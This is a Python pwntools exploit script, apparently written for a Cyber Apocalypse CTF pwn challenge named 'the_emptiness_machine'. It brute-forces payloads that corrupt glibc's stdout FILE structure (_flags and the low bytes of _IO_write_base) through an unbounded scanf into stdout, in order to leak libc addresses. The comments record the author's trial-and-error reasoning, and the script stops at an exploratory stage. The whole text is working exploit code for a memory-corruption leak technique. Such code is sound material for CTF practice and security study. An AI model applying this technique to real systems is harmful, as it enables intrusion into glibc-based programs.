from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

# In libc 2.39:
# _IO_2_1_stdout_ is at libc offset 0x2045c0
# stdout._shortbuf is at 0x204643
# Original _IO_write_base = 0x<libc_base_high>204643

# We want to construct a payload for scanf("%40s", stdout)
# that modifies _flags and _IO_write_base so printf leaks libc!

# Flags that enable output without crash:
# 0xfbad1800 (or 0xfbad2887, 0xfbad1887)

fl = 0xfbad1800

# Let's test sending 33, 34, 35 bytes where we specify the low bytes of _IO_write_base
# e.g.:
# 33B: b"\x00" -> sets write_base low byte to 0x00, byte 1 is set to \x00 by scanf null term
# 34B: b"\x00\x46" -> sets write_base low 2 bytes to 0x4600. Byte 2 (0x40) set to \x00 by scanf!
# 35B: b"\x00\x46\x40" -> sets write_base low 3 bytes to 0x404600! Byte 3 (0xe5) set to \x00 by scanf!

# Wait! Look at 35B:
# write_base byte 0: 0x00
# write_base byte 1: 0x46
# write_base byte 2: 0x40
# write_base byte 3: set to 0x00 by scanf null terminator!
# Wait! Byte 3 is part of the high address (0x7f.. or 0x72..)! If byte 3 is set to 0x00, high address is cleared!

# What if 33B or 34B or 35B?
# Wait! What if we set write_base low byte to a byte that doesn't change byte 1, or what if write_base = _IO_2_1_stdout_?
# Wait! How many bytes is _IO_write_base? 8 bytes!
# In 64-bit Linux user space addresses: 0x00007f... or 0x000072...
# Bytes 6 and 7 are ALWAYS 0x00 0x00!

# Let's test ALL possibilities systematically!

results = []

for fl in [0xfbad1800, 0xfbad2887, 0xfbad1887]:
    for b_write_base in [
        b"\x00\x46", # 34B
        b"\x80\x45", # 34B
        b"\x00\x45", # 34B
        b"\xe0\x44", # 34B
        b"\x00\x44", # 34B
        b"\x80",     # 33B
        b"\x00",     # 33B
    ]:
        p = process([loader, '--library-path', libc_dir, elf.path])
        p.recvuntil(b": ")
        payload = p32(fl) + p32(0) + p64(0)*3 + b_write_base
        p.sendline(payload)
        try:
            res = p.recv(timeout=1.5)
            if len(res) > 175:
                print(f"[*** LEAK SUCCESS! ***] fl={hex(fl)} len_b={len(b_write_base)} wb={repr(b_write_base)}")
                print(f"Total output len={len(res)}")
                leak = res[175:]
                print("Leaked bytes (first 64):")
                print(hexdump(leak[:64]))
                results.append((fl, b_write_base, leak))
        except Exception as e:
            pass
        p.close()

if not results:
    print("No leaks with simple payloads yet. Testing wider range...")
